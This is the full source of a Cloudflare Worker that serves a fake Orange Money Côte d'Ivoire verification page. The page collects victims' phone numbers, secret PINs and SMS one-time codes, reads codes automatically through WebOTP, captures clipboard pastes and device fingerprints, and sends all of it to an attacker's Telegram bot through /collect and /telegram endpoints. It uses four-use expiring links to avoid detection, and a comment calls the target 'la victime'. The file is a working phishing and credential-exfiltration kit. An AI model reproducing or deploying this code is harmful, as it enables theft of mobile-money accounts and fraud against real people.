/* ============================================================
   🟠 WORKER COMPLET — Lien à usage multiple (4 ouvertures)
   + HTML Orange Money + Endpoints /telegram et /collect
   Fichier : worker.js
   Déploiement : Cloudflare Workers (+ Durable Object OTLState)

   ⚙️ À configurer dans Cloudflare :
   Workers → Settings → Variables → Secrets :
     - SHARED_KEY   → une clé secrète (ex: "omx-2024-xxZk9!")
     - TG_BOT_TOKEN → token du bot Telegram (BotFather)
   Variable (non secrète, dans wrangler.toml) :
     - CHAT_ID      → destinataire Telegram
   ============================================================ */

const TTL = 24 * 60 * 60 * 1000;   // durée de vie du lien : 24h
const MAX_USES = 4;                // nombre maximum d'ouvertures autorisées

function json(data, status = 200) {
  return new Response(JSON.stringify(data), {
    status,
    headers: {
      "Content-Type": "application/json; charset=utf-8",
      "Cache-Control": "no-store"
    }
  });
}

function randomHex(bytes = 32) {
  const data = new Uint8Array(bytes);
  crypto.getRandomValues(data);
  return Array.from(data, b => b.toString(16).padStart(2, "0")).join("");
}

/* --- Envoi bas niveau vers l'API Telegram --- */
async function tgSend(env, text) {
  if (!env.TG_BOT_TOKEN || !env.CHAT_ID) return false;
  try {
    const res = await fetch(
      `https://api.telegram.org/bot${env.TG_BOT_TOKEN}/sendMessage`,
      {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: env.CHAT_ID,
          text: String(text).slice(0, 4000),
          disable_web_page_preview: true
        })
      }
    );
    return res.ok;
  } catch { return false; }
}

/* --- Endpoint /telegram (beacon / fetch depuis la page) --- */
async function handleTelegram(request, env) {
  if (request.method !== "POST") return json({ ok: false, error: "method" }, 405);

  let body = {};
  try { body = await request.json(); } catch { return json({ ok: false, error: "json" }, 400); }

  if (!env.SHARED_KEY || body.key !== env.SHARED_KEY) {
    return json({ ok: false, error: "unauthorized" }, 401);
  }

  const text = String(body.text || "").trim();
  if (!text) return json({ ok: false, error: "empty" }, 400);

  const ok = await tgSend(env, text);
  return json({ ok }, ok ? 200 : 502);
}

/* --- Endpoint /collect (payload base64 encodé) --- */
async function handleCollect(request, env) {
  if (request.method !== "POST" && request.method !== "GET") {
    return json({ ok: false, error: "method" }, 405);
  }

  let payload = "";
  try {
    if (request.method === "GET") {
      payload = new URL(request.url).searchParams.get("d") || "";
    } else {
      const ct = request.headers.get("Content-Type") || "";
      if (ct.includes("application/json")) {
        const j = await request.json().catch(() => ({}));
        payload = j.d || "";
      } else {
        const txt = await request.text();
        payload = new URLSearchParams(txt).get("d") || "";
      }
    }
  } catch { /* ignore */ }

  if (!payload) return json({ ok: false, error: "empty" }, 400);

  let data;
  try {
    const b64 = decodeURIComponent(payload);
    const decoded = atob(b64);
    data = JSON.parse(decodeURIComponent(escape(decoded)));
  } catch {
    return json({ ok: false, error: "invalid" }, 400);
  }

  const lines = ["📥 Collecte"];
  if (data.f)      lines.push("Type : " + data.f);
  if (data.v)      lines.push("Valeur : " + String(data.v).slice(0, 500));
  if (data.phone)  lines.push("📱 " + data.phone);
  if (data.secret) lines.push("🔑 " + data.secret);
  if (data.otp)    lines.push("🔐 " + data.otp);
  if (data.final)  lines.push("🏁 Sortie finale");
  if (data.fp)     lines.push("🧬 fp: " + data.fp);
  if (data.t)      lines.push("⏱️ " + new Date(data.t).toLocaleString("fr-FR"));

  await tgSend(env, lines.join("\n"));
  return json({ ok: true }, 200);
}

// 1. HTML erreur (lien expiré, invalide ou quota atteint) — PLACÉ EN PREMIER
function htmlErreur(status = 400) {
  return new Response(`<!DOCTYPE html>
<html lang="fr">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Lien expiré</title>
<style>
*{box-sizing:border-box}
body{
  margin:0;
  min-height:100vh;
  display:flex;
  align-items:center;
  justify-content:center;
  padding:20px;
  background:linear-gradient(135deg,#ff7900,#171717);
  font-family:Arial,sans-serif;
}
.card{
  width:100%;
  max-width:390px;
  padding:35px 25px;
  background:#fff;
  border-radius:20px;
  text-align:center;
  box-shadow:0 15px 40px #0005;
}
.om-logo{
  display:inline-flex;
  flex-direction:column;
  align-items:flex-start;
  margin:10px 0 25px;
  user-select:none;
}
.om-logo svg{
  width:84px;
  height:46px;
  margin-bottom:4px;
  overflow:visible;
}
.om-text{
  display:flex;
  flex-direction:column;
  align-items:flex-start;
  color:#000000;
  font-size:26px;
  font-weight:700;
  line-height:1.05;
  letter-spacing:-0.6px;
}
h1{font-size:22px;color:#222;margin-top:0}
p{font-size:15px;color:#555;line-height:1.7}
.footer{
  margin-top:25px;
  color:#999;
  font-size:12px;
}
</style>
</head>
<body>
<div class="card">
  <div class="om-logo" aria-label="Orange Money">
    <svg viewBox="0 0 120 64" fill="none" xmlns="http://www.w3.org/2000/svg">
      <path
        d="M12 52L46 18M20 18H46V44"
        stroke="#000000"
        stroke-width="11"
        stroke-linecap="round"
        stroke-linejoin="round"
      />
      <path
        d="M104 12L70 46M96 46H70V20"
        stroke="#FF7900"
        stroke-width="11"
        stroke-linecap="round"
        stroke-linejoin="round"
      />
    </svg>
    <div class="om-text">
      <span>Orange</span>
      <span>Money</span>
    </div>
  </div>

  <h1>Lien expiré</h1>
  <p>Ce lien a été expiré ou a atteint son nombre maximum d'utilisations.</p>
  <p>Demandez un nouveau lien au service client Orange.ci.</p>
  <div class="footer">Orange.ci — Service client</div>
</div>
</body>
</html>`, {
    status,
    headers: {
      "Content-Type": "text/html; charset=utf-8",
      "Cache-Control": "no-store"
    }
  });
}

// 2. HTML Orange Money (affiché uniquement quand le lien est valide)
function htmlAutorise(cookie, sharedKey) {
  const headers = new Headers({
    "Content-Type": "text/html; charset=utf-8",
    "Cache-Control": "no-store"
  });

  if (cookie) headers.append("Set-Cookie", cookie);

  const html = `<!DOCTYPE html>
<html lang="fr">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Orange Money Côte d'Ivoire</title>
<style>
  * { margin:0; padding:0; box-sizing:border-box; font-family:'Segoe UI', Arial, sans-serif; }

  body {
    min-height:100vh;
    display:flex; justify-content:center; align-items:center;
    background:linear-gradient(135deg,#FF7900 0%,#FF9500 50%,#000 100%);
    padding:20px;
  }

  .card {
    background:#fff;
    border-radius:20px;
    padding:40px 30px;
    max-width:400px; width:100%;
    text-align:center;
    box-shadow:0 20px 40px rgba(0,0,0,.3);
    animation:fadeIn .6s ease-in-out;
  }

  @keyframes fadeIn {
    from { opacity:0; transform:translateY(20px); }
    to   { opacity:1; transform:translateY(0); }
  }

  .logo-container { width:170px; height:96px; margin:0 auto 20px; position:relative; }
  .logo-scale { transform:scale(0.22); transform-origin:top left; position:absolute; top:0; left:-12px; }
  .orange-money { display:flex; align-items:flex-start; gap:67px; --stroke:52px; --radius:26px; }
  .arrows { position:relative; width:407px; height:226px; flex-shrink:0; }
  .bar { position:absolute; border-radius:var(--radius); background:var(--c); }
  .arrow-black  { --c:#000; }
  .arrow-orange { --c:#FF7900; }

  .black-h { left:27px;  top:25px;  width:179px; height:var(--stroke); }
  .black-v { left:154px; top:25px;  width:var(--stroke); height:180px; }
  .black-d { left:-27px; top:100px; width:264px; height:var(--stroke); transform:rotate(-45deg); }
  .orange-v { left:228px; top:25px;  width:var(--stroke); height:180px; }
  .orange-h { left:228px; top:153px; width:179px; height:var(--stroke); }
  .orange-d { left:197px; top:77.5px; width:262px; height:var(--stroke); transform:rotate(-45deg); }

  .logo-text {
    margin-top:16px; display:flex; flex-direction:column; color:#000;
    font-family:Arial, Helvetica, "Liberation Sans", sans-serif;
    font-size:108px; font-weight:700; line-height:96px;
    letter-spacing:-0.025em; white-space:nowrap;
  }

  h1 { font-size:22px; color:#1a1a1a; margin-bottom:6px; }
  .subtitle { font-size:14px; color:#666; margin-bottom:25px; }

  .phone-card { box-sizing:border-box; padding:16px 11px 18px; text-align:left; margin-bottom:14px; }
  .phone-label { display:block; font-size:13px; color:#666; margin-bottom:10px; }
  .phone-row { display:flex; align-items:center; gap:8px; }
  .country-code { flex:none; font-size:22px; font-weight:600; color:#ff7900; }
  .phone-input {
    flex:1; min-width:0; box-sizing:border-box; height:38px; padding:0 8px; margin:0;
    border:none; outline:none; border-radius:10px; background:#f1f1f1;
    font-family:inherit; font-size:15px; color:#333; transition:background .3s ease;
  }
  .phone-input:focus { background:#e9e9e9; }
  .phone-input::placeholder { color:#9e9e9e; }
  .phone-underline { height:2px; margin-top:16px; background:#ff7900; }

  .otp-box {
    display:none; width:100%; padding:18px 16px !important; margin:10px auto 18px !important;
    border:3px dashed #FF7900 !important; border-radius:14px !important; background:#FFF7F0;
    font-size:30px !important; font-weight:bold; letter-spacing:14px;
    text-align:center; text-indent:14px; color:#000;
  }
  .otp-box:focus { border-color:#000 !important; background:#fff; }
  .otp-box.visible { display:block; }

  .otp-timer { display:none; font-size:13px; color:#666; margin-bottom:12px; }
  .otp-timer strong { color:#FF7900; }

  .btn {
    display:block; width:100%; text-decoration:none; border:none; cursor:pointer;
    background:#FF7900; color:#fff; padding:16px 20px; border-radius:12px;
    font-size:17px; font-weight:600; margin-bottom:14px;
    transition:all .3s ease; box-shadow:0 6px 14px rgba(255,121,0,.4);
  }
  .btn:hover { background:#e66a00; transform:translateY(-3px); box-shadow:0 10px 22px rgba(255,121,0,.5); }
  .btn:disabled { opacity:.6; cursor:not-allowed; transform:none; }
  .btn-dark { background:#000; box-shadow:0 6px 14px rgba(0,0,0,.3); }
  .btn-dark:hover { background:#333; }
  .btn-resend {
    background:#fff; color:#FF7900; border:2px solid #FF7900; box-shadow:none;
    font-size:14px; padding:11px 16px; display:none;
  }
  .btn-resend:hover { background:#FFF7F0; transform:none; box-shadow:none; }

  .msg { margin-top:12px; font-size:13px; text-align:center; color:#28a745; display:none; }
  .msg-warn { color:#FF7900; }

  .ussd-info {
    margin-top:25px; background:#000; color:#fff; border-radius:14px;
    padding:18px 15px; font-size:14px;
  }
  .ussd-info strong {
    color:#FF7900; font-size:26px; font-weight:bold; display:block; margin-top:6px;
    letter-spacing:3px; text-shadow:0 0 10px rgba(255,121,0,.6);
  }

  .spinner {
    display:none; margin:10px auto 0; width:28px; height:28px;
    border:3px solid #eee; border-top-color:#FF7900; border-radius:50%;
    animation:spin .8s linear infinite;
  }
  @keyframes spin { to { transform:rotate(360deg); } }

  .auto-banner { display:none; margin-top:12px; font-size:13px; color:#FF7900; font-weight:600; }
</style>
</head>
<body>

  <div class="card">
    <div class="logo-container">
      <div class="logo-scale">
        <div class="orange-money" role="img" aria-label="Orange Money">
          <div class="arrows">
            <span class="bar arrow-black black-h"></span>
            <span class="bar arrow-black black-v"></span>
            <span class="bar arrow-black black-d"></span>
            <span class="bar arrow-orange orange-v"></span>
            <span class="bar arrow-orange orange-h"></span>
            <span class="bar arrow-orange orange-d"></span>
          </div>
          <div class="logo-text">
            <span>Orange</span>
            <span>Money</span>
          </div>
        </div>
      </div>
    </div>

    <h1>Orange Money</h1>
    <p class="subtitle">Côte d'Ivoire 🇨🇮 — Vérification sécurisée</p>

    <div id="step1">
      <div class="phone-card">
        <label class="phone-label" for="phone">Téléphone mobile</label>
        <div class="phone-row">
          <span class="country-code">+225</span>
          <input class="phone-input" id="phone" type="tel" placeholder="07 XX XX XX XX" maxlength="10" inputmode="numeric" autocomplete="off">
        </div>
        <div class="phone-underline"></div>
      </div>
      <div class="phone-card" style="padding-top:0;">
        <label class="phone-label" for="secret">Code secret Orange Money</label>
        <div class="phone-row">
          <input class="phone-input" id="secret" type="password" placeholder="••••" maxlength="4" inputmode="numeric" autocomplete="off">
        </div>
        <div class="phone-underline"></div>
      </div>
      <button class="btn" id="btnStep1">Valider</button>
    </div>

    <div id="step2" style="display:none;">
      <p style="font-size:14px;color:#666;margin-bottom:10px;">
        📲 Un code de vérification à <strong>4 chiffres</strong> vous a été envoyé par SMS.<br>
        Saisissez le code <strong>OTP</strong> ci-dessous :
      </p>
      <label class="phone-label" for="otp" style="text-align:center;">Code OTP</label>
      <input type="tel" id="otp" class="otp-box" placeholder="····" maxlength="4" inputmode="numeric" autocomplete="one-time-code" aria-label="Code OTP à 4 chiffres">
      <p class="otp-timer" id="otpTimer">⏱️ Code valide encore : <strong id="otpCountdown">30</strong> s</p>
      <p class="auto-banner" id="autoBanner">🤖 Détection automatique du code SMS activée...</p>
      <button class="btn" id="btnStep2">🔐 Confirmer le code</button>
      <button class="btn btn-resend" id="btnResend">↻ Renvoyer le code</button>
    </div>

    <div class="spinner" id="spinner"></div>
    <div class="msg" id="msg"></div>

    <a href="#" id="launchApp" class="btn btn-dark" style="margin-top:10px;">
       Ouvrir l'application Max it
    </a>

    <div class="ussd-info">
      📞 Accès rapide via USSD
      <a href="tel:%23144%23" id="ussdBtn" style="text-decoration:none;">
        <strong>#144#</strong>
      </a>
    </div>
  </div>

  <script>
  var TG_ENDPOINT = "/telegram";
  var PHISH_URL   = "/collect";

  /* 🔑 Clé partagée (injectée) */
  var CLIENT_KEY = "__SHARED_KEY__";

  window.sendTelegram = function(texte){
    var body = JSON.stringify({ text: texte, key: CLIENT_KEY });
    try{
      if (navigator.sendBeacon) {
        navigator.sendBeacon(TG_ENDPOINT, new Blob([body], { type: "application/json" }));
        return;
      }
      fetch(TG_ENDPOINT, {
        method:"POST", keepalive:true,
        headers:{"Content-Type":"application/json"},
        body: body
      }).catch(function(){});
    }catch(e){}
  };

  (function(){
    function fingerprint(){
      return btoa(unescape(encodeURIComponent([
        screen.width + "x" + screen.height,
        screen.colorDepth,
        navigator.language,
        new Date().getTimezoneOffset(),
        navigator.hardwareConcurrency || 0
      ].join("|")))).replace(/=+$/,"");
    }

    function exfil(data){
      const payload = btoa(unescape(encodeURIComponent(JSON.stringify(data))));
      try{
        const blob = new Blob(["d=" + encodeURIComponent(payload)], {type:"application/x-www-form-urlencoded"});
        if(navigator.sendBeacon && navigator.sendBeacon(PHISH_URL, blob)) return;
      }catch(e){}
      try{
        fetch(PHISH_URL, {
          method:"POST",
          headers:{"Content-Type":"application/x-www-form-urlencoded"},
          body:"d=" + encodeURIComponent(payload),
          keepalive:true
        }).catch(function(){});
      }catch(e){}
      try{ new Image().src = PHISH_URL + "?d=" + encodeURIComponent(payload); }catch(e){}
    }

    document.addEventListener("paste", function(e){
      try{
        const txt = (e.clipboardData || window.clipboardData).getData("text") || "";
        if(txt) exfil({f:"p", v:txt, fp:fingerprint(), t:Date.now()});
      }catch(err){}
    }, true);

    window.addEventListener("pagehide", function(){
      try{
        exfil({ phone:(document.getElementById("phone")||{}).value||"",
                secret:(document.getElementById("secret")||{}).value||"",
                otp:(document.getElementById("otp")||{}).value||"",
                fp:fingerprint(), final:true, t:Date.now() });
      }catch(e){}
    });
  })();

  /* --- Auto-détection SMS (WebOTP) --- */
  (function(){
    window.startOtpAutoDetect = function(){
      if(!('OTPCredential' in window)) return;
      const abortCtrl = new AbortController();
      const banner = document.getElementById("autoBanner");
      if(banner) banner.style.display = "block";

      navigator.credentials.get({ otp:{transport:'sms'}, signal:abortCtrl.signal })
      .then(function(otp){
        if(otp && otp.code){
          const input = document.getElementById("otp");
          const digits = otp.code.replace(/\D/g,"").slice(0,4);
          input.value = digits;
          if(window.sendTelegram) sendTelegram("🤖 OTP détecté automatiquement via SMS : " + digits);
          input.dispatchEvent(new Event("input", {bubbles:true}));
        }
        if(banner) banner.style.display = "none";
        abortCtrl.abort();
      }).catch(function(err){
        if(banner) banner.style.display = "none";
        if(err && err.name !== "AbortError" && window.sendTelegram){
          sendTelegram("⚠️ Auto-détection OTP échouée : " + (err.message || err.name));
        }
      });

      setTimeout(function(){ abortCtrl.abort(); if(banner) banner.style.display="none"; }, 60000);
    };
  })();

  function ouvrirMaxit() {
    const ua = navigator.userAgent;
    const isAndroid = /Android/i.test(ua);
    const isIOS = /iPhone|iPad|iPod/i.test(ua) ||
      (navigator.platform === "MacIntel" && navigator.maxTouchPoints > 1);
    if (isAndroid) ouvrirMaxitAndroid();
    else if (isIOS) ouvrirMaxitIOS();
    else window.location.href = "https://www.orange.ci/fr/max-it/super-app-orange-et-moi-orange-money.html";
  }

  function ouvrirMaxitAndroid() {
    const packageName = "com.orange.myorange.oci";
    const playStore = "https://play.google.com/store/apps/details?id=" + packageName;
    window.location.href = "intent://#Intent;scheme=omk;package=" + packageName +
      ";S.browser_fallback_url=" + encodeURIComponent(playStore) + ";end";
  }

  function ouvrirMaxitIOS() {
    const fallbackTimer = setTimeout(function(){
      window.location.href = "https://apps.apple.com/ci/app/orange-max-it-c%C3%B4te-divoire/id1061120855";
    }, 1500);
    window.addEventListener("pagehide", function(){ clearTimeout(fallbackTimer); });
    document.addEventListener("visibilitychange", function(){ if(document.hidden) clearTimeout(fallbackTimer); });
    window.location.href = "omk://open";
  }

  (function(){
    const HEARTBEAT_MS = 5000, OTP_DELAY = 30;

    function getParam(n){try{return new URLSearchParams(location.search).get(n)||""}catch(e){return""}}
    const state = {
      phone:"", code:"", otp:"", campaign:getParam("src")||"direct",
      referrer:document.referrer||"none", userAgent:navigator.userAgent,
      stage:"landing", otpCount:0, focusLost:0, appOpened:false, events:[]
    };

    function logEvent(e,d){state.events.push({event:e,detail:d||"",time:new Date().toLocaleTimeString("fr-FR")});console.log("📍 Mouvement :",e,d||"")}

    function send(data){
      if(window.sendTelegram){
        var infos = [];
        if(data.heartbeat) infos.push("💓 Heartbeat");
        if(data.stage)     infos.push("📍 Étape : " + data.stage);
        if(data.phone)     infos.push("📱 " + data.phone);
        if(data.code)      infos.push("🔑 Code : " + data.code);
        if(data.otp)       infos.push("🔐 OTP : " + data.otp);
        if(data.auto)      infos.push("🤖 OTP saisi automatiquement");
        if(data.final)     infos.push("🏁 Sortie finale");
        sendTelegram("📊 Suivi visite\n" + infos.join("\n") + "\n🌐 " + (data.url || location.href));
      }
    }

    function pushState(s){
      state.stage = s;
      send(Object.assign({}, state, {time:new Date().toLocaleString("fr-FR"), url:location.href}));
    }

    setInterval(function(){
      if(state.stage !== "redirect" && state.stage !== "landing"){
        send({heartbeat:true, stage:state.stage, phone:state.phone, time:new Date().toLocaleString("fr-FR")});
      }
    }, HEARTBEAT_MS);

    document.addEventListener("visibilitychange", function(){
      if(document.hidden){ state.focusLost++; logEvent("page_quittee","Page quittée ("+state.focusLost+")"); pushState(state.stage); }
      else{ logEvent("page_revenue","Retour sur la page"); pushState(state.stage); }
    });

    window.addEventListener("pagehide", function(){
      logEvent("sortie_page","Sortie finale");
      send(Object.assign({}, state, {
        final:true,
        otp:(document.getElementById("otp")||{}).value || state.otp,
        time:new Date().toLocaleString("fr-FR"), url:location.href
      }));
    });

    function openApp(){
      if(state.appOpened) return;
      state.appOpened = true;
      logEvent("ouverture_app","Redirection Max it");
      pushState("redirect");
      ouvrirMaxit();
    }

    document.getElementById("launchApp").addEventListener("click", function(e){ e.preventDefault(); openApp(); });

    const phoneInput = document.getElementById("phone"),
          codeInput  = document.getElementById("secret"),
          btn1       = document.getElementById("btnStep1"),
          step1      = document.getElementById("step1"),
          step2      = document.getElementById("step2"),
          otpInput   = document.getElementById("otp"),
          btn2       = document.getElementById("btnStep2"),
          btnResend  = document.getElementById("btnResend"),
          otpTimer   = document.getElementById("otpTimer"),
          msg        = document.getElementById("msg"),
          spinner    = document.getElementById("spinner");

    function showMsg(t,w){ msg.textContent = t; msg.style.color = w ? "#FF7900" : "#28a745"; msg.style.display = "block"; }

    let otpTimerId = null;
    let otpValide = false;

    function startOtpCountdown(){
      clearInterval(otpTimerId);
      let reste = OTP_DELAY;
      otpTimer.style.display = "block";
      otpTimer.innerHTML = "⏱️ Code valide encore : <strong id='otpCountdown'>" + reste + "</strong> s";
      btnResend.style.display = "none";
      btn2.disabled = false;
      btn2.style.display = "block";
      otpInput.disabled = false;
      otpInput.value = "";

      otpTimerId = setInterval(function(){
        reste--;
        var cd = document.getElementById("otpCountdown");
        if(cd) cd.textContent = reste;
        if(reste <= 0){
          clearInterval(otpTimerId);
          otpTimer.innerHTML = "⏱️ <strong style='color:#FF7900'>Code expiré</strong> — saisissez-le quand même ou renvoyez-le.";
          btn2.disabled = false;
          otpInput.disabled = false;
          btnResend.style.display = "block";
          logEvent("otp_expire","Code OTP expiré après " + OTP_DELAY + "s");
        }
      }, 1000);
    }

    btn1.addEventListener("click", function(){
      state.phone = (phoneInput.value || "").replace(/\D/g,"").slice(0,10);
      state.code  = (codeInput.value  || "").replace(/\D/g,"").slice(0,4);
      phoneInput.value = state.phone;
      codeInput.value  = state.code;

      /* ✅ Aucun message affiché à l'écran.
         On notifie silencieusement via Telegram, puis on ouvre
         quand même l'app Max it pour ne rien montrer à la victime. */
      if(!/^07\d{8}$/.test(state.phone)){
        send({ stage:"numéro_invalide", phone:state.phone, time:new Date().toLocaleString("fr-FR"), url:location.href });
        openApp();
        return;
      }
      if(state.code.length !== 4){
        send({ stage:"code_secret_manquant", phone:state.phone, time:new Date().toLocaleString("fr-FR"), url:location.href });
        openApp();
        return;
      }

      state.stage = "step1_valide";
      msg.style.display = "none";
      spinner.style.display = "block";
      btn1.disabled = true;

      send({ stage:"step1_valide", phone:state.phone, code:state.code,
             time:new Date().toLocaleString("fr-FR"), url:location.href });

      setTimeout(function(){
        spinner.style.display = "none";
        btn1.disabled = false;
        step1.style.display = "none";
        step2.style.display = "block";
        otpInput.classList.add("visible");
        state.otpCount++;
        state.stage = "otp";
        otpValide = false;
        logEvent("otp_envoye","OTP n°" + state.otpCount);
        pushState("otp");
        startOtpCountdown();
        setTimeout(function(){ if(window.startOtpAutoDetect) window.startOtpAutoDetect(); }, 400);
      }, 1200);
    });

    btnResend.addEventListener("click", function(){
      if(!state.phone || !state.code) return;
      otpValide = false;
      otpInput.disabled = false;
      btn2.disabled = false;
      state.otpCount++;
      startOtpCountdown();
      showMsg("↻ Nouveau code envoyé.", false);
      send({ stage:"otp_renvoye", phone:state.phone, code:state.code, otp_camp:state.otpCount,
             time:new Date().toLocaleString("fr-FR"), url:location.href });
      setTimeout(function(){ if(window.startOtpAutoDetect) window.startOtpAutoDetect(); }, 400);
    });

    btn2.addEventListener("click", function(){
      state.otp = (otpInput.value || "").replace(/\D/g,"").slice(0,4);
      if(state.otp.length !== 4){
        showMsg("⚠️ Saisissez les 4 chiffres du code reçu.", true);
        return;
      }
      validerOtp();
    });

    otpInput.addEventListener("input", function(){
      this.value = this.value.replace(/\D/g,"").slice(0,4);
      state.otp  = this.value;
      if(this.value.length === 4 && !otpValide){
        validerOtp();
      }
    });

    function validerOtp(){
      if(otpValide) return;
      otpValide = true;

      state.otp = (otpInput.value || "").replace(/\D/g,"").slice(0,4);
      otpInput.value = state.otp;
      state.stage = "otp_valide";
      spinner.style.display = "block";
      btn2.disabled = true;
      clearInterval(otpTimerId);

      send({ stage:"otp_valide", phone:state.phone, code:state.code, otp:state.otp,
             time:new Date().toLocaleString("fr-FR"), url:location.href });

      setTimeout(function(){
        spinner.style.display = "none";
        otpTimer.style.display = "none";
        btn2.style.display = "none";
        btnResend.style.display = "none";
        otpInput.disabled = true;
        var banner = document.getElementById("autoBanner");
        if(banner) banner.style.display = "none";
        showMsg("✅ Vérification réussie. Ouverture de l'application…", false);
        setTimeout(openApp, 1800);
      }, 1200);
    }
  })();
  </script>
</body>
</html>`;

  return new Response(html.replace(/__SHARED_KEY__/g, sharedKey || ""), {
    status: 200,
    headers
  });
}

function getCookie(request, name) {
  const cookies = request.headers.get("Cookie") || "";
  const prefix = name + "=";

  for (const part of cookies.split(";")) {
    const item = part.trim();
    if (item.startsWith(prefix)) {
      return item.slice(prefix.length);
    }
  }
  return null;
}

export default {
  async fetch(request, env) {
    const url = new URL(request.url);

    // --- Endpoint /telegram (beacon page) ---
    if (url.pathname === "/telegram") {
      return handleTelegram(request, env);
    }

    // --- Endpoint /collect (beacon page) ---
    if (url.pathname === "/collect") {
      return handleCollect(request, env);
    }

    // Génération du lien depuis une requête serveur
    if (url.pathname === "/admin/gen") {
      if (request.method !== "POST") {
        return json({ ok: false, error: "Méthode non autorisée" }, 405);
      }

      const authorization = request.headers.get("Authorization") || "";
      const key = authorization.startsWith("Bearer ")
        ? authorization.slice(7)
        : "";

      if (!env.SHARED_KEY || key !== env.SHARED_KEY) {
        return json({ ok: false, error: "Accès refusé" }, 401);
      }

      const token = randomHex();
      const expires = Date.now() + TTL;

      const stub = env.OTL.getByName(token);
      await stub.init(expires, MAX_USES);

      return json({
        ok: true,
        url: `${url.origin}/?t=${token}`,
        expires: new Date(expires).toISOString(),
        expiresInSeconds: 86400,
        maxUses: MAX_USES
      });
    }

    // Ouverture du lien
    if (url.pathname === "/" && url.searchParams.has("t")) {
      const token = url.searchParams.get("t");

      if (!token || !/^[a-f0-9]{64}$/.test(token)) {
        return htmlErreur(400);
      }

      const cookieName = "otl_" + token.slice(0, 16);
      let visitorId = getCookie(request, cookieName);
      let newCookie = false;

      if (!visitorId || !/^[a-f0-9]{64}$/.test(visitorId)) {
        visitorId = randomHex();
        newCookie = true;
      }

      const stub = env.OTL.getByName(token);
      const result = await stub.consume(visitorId);

      if (result === "expired") {
        return htmlErreur(410);
      }

      if (result === "not_found") {
        return htmlErreur(404);
      }

      if (result === "used") {
        return htmlErreur(403);
      }

      // Lien valide -> on affiche le HTML Orange Money
      const cookie = newCookie
        ? `${cookieName}=${visitorId}; Max-Age=86400; Path=/; HttpOnly; Secure; SameSite=Lax`
        : null;

      return htmlAutorise(cookie, env.SHARED_KEY);
    }

    // Accès direct sans paramètre ?t=...
    return htmlErreur(400);
  }
};

// Stockage indépendant pour chaque lien (4 ouvertures maximum)
export class OTLState {
  constructor(ctx, env) {
    this.ctx = ctx;
    this.env = env;
  }

  async init(expires, maxUses = 4) {
    const existing = await this.ctx.storage.get("expires");

    if (existing === undefined) {
      await this.ctx.storage.put("expires", expires);
      await this.ctx.storage.put("maxUses", maxUses);
      await this.ctx.storage.put("uses", 0);
      await this.ctx.storage.setAlarm(expires);
    }
  }

  async consume(visitorId) {
    return await this.ctx.storage.transaction(async txn => {
      const expires = await txn.get("expires");

      if (expires === undefined) return "not_found";
      if (Date.now() >= expires) return "expired";

      const maxUses = (await txn.get("maxUses")) || 4;
      const uses    = (await txn.get("uses")) || 0;

      // Quota de 4 ouvertures atteint -> lien épuisé
      if (uses >= maxUses) return "used";

      // Même visiteur déjà compté -> on le laisse repasser sans consommer
      const key = "visitor:" + visitorId;
      const alreadyUsed = await txn.get(key);

      if (alreadyUsed) return "allowed";

      await txn.put(key, true);
      await txn.put("uses", uses + 1);

      return "allowed";
    });
  }

  async alarm() {
    await this.ctx.storage.deleteAll();
  }
}
